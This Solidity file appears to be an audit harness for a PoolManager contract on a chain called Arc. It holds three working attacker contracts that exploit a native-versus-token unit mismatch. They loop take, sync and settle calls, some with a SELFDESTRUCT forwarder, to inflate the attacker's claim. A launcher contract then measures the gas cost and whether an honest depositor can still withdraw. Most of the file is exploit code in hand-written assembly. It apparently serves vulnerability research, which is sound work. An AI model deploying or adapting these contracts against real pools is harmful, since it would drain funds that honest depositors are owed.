// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.26;

// Cycle 48, arc-face-unit-ledger. Leanest attacker rounds for the unit mismatch, for gas measurement.
// Variant A: a new Pusher (CREATE + SELFDESTRUCT) per round                          (cycle-47 shape)
// Variant B: a pre-existing 3-byte forwarder (PUSH0 CALLDATALOAD SELFDESTRUCT) per round
// Variant C: the attacker contract itself is the pre-existing forwarder: take(native, C, 1) runs C's
//            receive(), which calls sync(face) and then SELFDESTRUCTs the wei back into the manager.
//            No capital, no new contract per round, two manager calls per round.
// B and C need the forwarding contract to exist before the transaction (EIP-6780: no deletion; Arc refuses
// value to an account that self-destructed in the same transaction), so their code is placed with an
// eth_call state override. PM_PRED is the CREATE address of the manager deployed by GasLauncher.

import {PoolManager} from "../src/PoolManager.sol";
import {IPoolManager} from "../src/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "../src/interfaces/callback/IUnlockCallback.sol";
import {Currency} from "../src/types/Currency.sol";
import {ClaimHolder, Pusher, IFaceToken} from "./V1Actors.sol";

address constant LAUNCH = 0x00000000000000000000000000000000c0de0048; // nonce overridden to 1
address constant PM_PRED = 0x779ff2F7f388E2eb882aBC3bFC859a59B4Fc343b; // cast compute-address LAUNCH --nonce 1
address constant FACE = 0x3600000000000000000000000000000000000000;
address constant FORWARDER = 0x00000000000000000000000000000000c0DE0f48; // code 0x5f35ff
address constant LEAN_B = 0x00000000000000000000000000000000C0De0b48;
address constant LEAN_C = 0x00000000000000000000000000000000c0De0C48;
uint256 constant UNIT_HINT = 1; // wei taken and pushed back per round

contract LeanA is IUnlockCallback {
    receive() external payable {}

    function attack(uint256 n) external {
        IPoolManager(PM_PRED).unlock(abi.encode(n));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == PM_PRED);
        uint256 n = abi.decode(data, (uint256));
        IPoolManager pm = IPoolManager(PM_PRED);
        Currency face = Currency.wrap(FACE);
        for (uint256 i; i < n; ++i) {
            pm.take(Currency.wrap(address(0)), address(this), 1);
            pm.sync(face);
            new Pusher{value: 1}(payable(PM_PRED));
            pm.settle();
        }
        pm.take(face, address(this), n);
        pm.settle{value: n}();
        return "";
    }
}

contract LeanB is IUnlockCallback {
    receive() external payable {}

    function attack(uint256 n) external {
        IPoolManager(PM_PRED).unlock(abi.encode(n));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == PM_PRED);
        uint256 n = abi.decode(data, (uint256));
        assembly ("memory-safe") {
            let p := mload(0x40)
            // take(address currency = 0, address to = this, uint256 amount = 1)
            mstore(p, 0x0b0d9c0900000000000000000000000000000000000000000000000000000000)
            mstore(add(p, 0x04), 0)
            mstore(add(p, 0x24), address())
            mstore(add(p, 0x44), 1)
            // sync(address face)
            mstore(add(p, 0x80), 0xa584119400000000000000000000000000000000000000000000000000000000)
            mstore(add(p, 0x84), FACE)
            // settle()
            mstore(add(p, 0xc0), 0x11da60b400000000000000000000000000000000000000000000000000000000)
            // forwarder calldata: the sink
            mstore(add(p, 0xe0), PM_PRED)
            for { let i := 0 } lt(i, n) { i := add(i, 1) } {
                if iszero(call(gas(), PM_PRED, 0, p, 0x64, 0, 0)) { revert(0, 0) }
                if iszero(call(gas(), PM_PRED, 0, add(p, 0x80), 0x24, 0, 0)) { revert(0, 0) }
                if iszero(call(gas(), FORWARDER, 1, add(p, 0xe0), 0x20, 0, 0)) { revert(0, 0) }
                if iszero(call(gas(), PM_PRED, 0, add(p, 0xc0), 0x04, 0, 0)) { revert(0, 0) }
            }
            // take(face, this, n) then settle{value: n}()
            mstore(add(p, 0x04), FACE)
            mstore(add(p, 0x44), n)
            if iszero(call(gas(), PM_PRED, 0, p, 0x64, 0, 0)) { revert(0, 0) }
            if iszero(call(gas(), PM_PRED, n, add(p, 0xc0), 0x04, 0, 0)) { revert(0, 0) }
            mstore(0x40, add(p, 0x100))
        }
        return "";
    }
}

contract LeanC is IUnlockCallback {
    /// Runs when the manager pays the 1 wei of take(native, this, 1): sync the face while the manager's
    /// balance is one wei down, then force the wei back in without running manager code.
    receive() external payable {
        assembly {
            mstore(0, 0xa584119400000000000000000000000000000000000000000000000000000000)
            mstore(4, FACE)
            if iszero(call(gas(), PM_PRED, 0, 0, 0x24, 0, 0)) { revert(0, 0) }
            selfdestruct(PM_PRED)
        }
    }

    function attack(uint256 n) external {
        IPoolManager(PM_PRED).unlock(abi.encode(n));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == PM_PRED);
        uint256 n = abi.decode(data, (uint256));
        assembly ("memory-safe") {
            let p := mload(0x40)
            mstore(p, 0x0b0d9c0900000000000000000000000000000000000000000000000000000000)
            mstore(add(p, 0x04), 0)
            mstore(add(p, 0x24), address())
            mstore(add(p, 0x44), 1)
            mstore(add(p, 0xc0), 0x11da60b400000000000000000000000000000000000000000000000000000000)
            for { let i := 0 } lt(i, n) { i := add(i, 1) } {
                if iszero(call(gas(), PM_PRED, 0, p, 0x64, 0, 0)) { revert(0, 0) }
                if iszero(call(gas(), PM_PRED, 0, add(p, 0xc0), 0x04, 0, 0)) { revert(0, 0) }
            }
            mstore(add(p, 0x04), FACE)
            mstore(add(p, 0x44), n)
            if iszero(call(gas(), PM_PRED, 0, p, 0x64, 0, 0)) { revert(0, 0) }
            if iszero(call(gas(), PM_PRED, n, add(p, 0xc0), 0x04, 0, 0)) { revert(0, 0) }
            mstore(0x40, add(p, 0x100))
        }
        return "";
    }
}

interface ILean {
    function attack(uint256 n) external;
}

/// Runtime placed at LAUNCH (nonce 1) by state override. Deploys this checkout's PoolManager at PM_PRED,
/// lets an honest holder deposit, runs `rounds` attacker rounds and reports gas and balances.
contract GasLauncher {
    struct Obs {
        uint256 chainId;
        uint256 baseFee;
        uint256 variant;
        uint256 rounds;
        uint256 pmNative0;
        uint256 pmFace0;
        uint256 attacker0;
        uint256 attacker1;
        bool attackOk;
        uint256 attackGas; // gas used by attack(rounds), execution only
        uint256 pmNative1;
        uint256 honestClaim;
        bool fullWithdrawOk;
        bool restWithdrawOk;
        uint256 honestClaimEnd; // unbacked part of the honest claim
    }

    /// variant 0 = A (deployed here), 1 = B (LEAN_B, FORWARDER pre-existing), 2 = C (LEAN_C pre-existing)
    function go(uint256 variant, uint256 rounds, uint256 honestAmount) external payable returns (Obs memory o) {
        o.chainId = block.chainid;
        o.baseFee = block.basefee;
        o.variant = variant;
        o.rounds = rounds;
        PoolManager pm = new PoolManager(address(0xdead0001));
        require(address(pm) == PM_PRED, "manager address prediction");
        ClaimHolder honest = new ClaimHolder(IPoolManager(address(pm)));
        honest.deposit{value: honestAmount}();
        address att = variant == 0 ? address(new LeanA()) : (variant == 1 ? LEAN_B : LEAN_C);
        if (variant < 2) {
            // A and B push from their own balance: `rounds` wei of working capital
            (bool f,) = att.call{value: rounds}("");
            require(f, "fund");
        }
        o.pmNative0 = address(pm).balance;
        o.pmFace0 = IFaceToken(FACE).balanceOf(address(pm));
        o.attacker0 = att.balance;
        uint256 g = gasleft();
        try ILean(att).attack(rounds) {
            o.attackOk = true;
        } catch {}
        o.attackGas = g - gasleft();
        o.attacker1 = att.balance;
        o.pmNative1 = address(pm).balance;
        o.honestClaim = honest.claim();
        try honest.withdraw(o.honestClaim) {
            o.fullWithdrawOk = true;
        } catch {}
        if (!o.fullWithdrawOk) {
            try honest.withdraw(address(pm).balance) {
                o.restWithdrawOk = true;
            } catch {}
        }
        o.honestClaimEnd = honest.claim();
    }
}
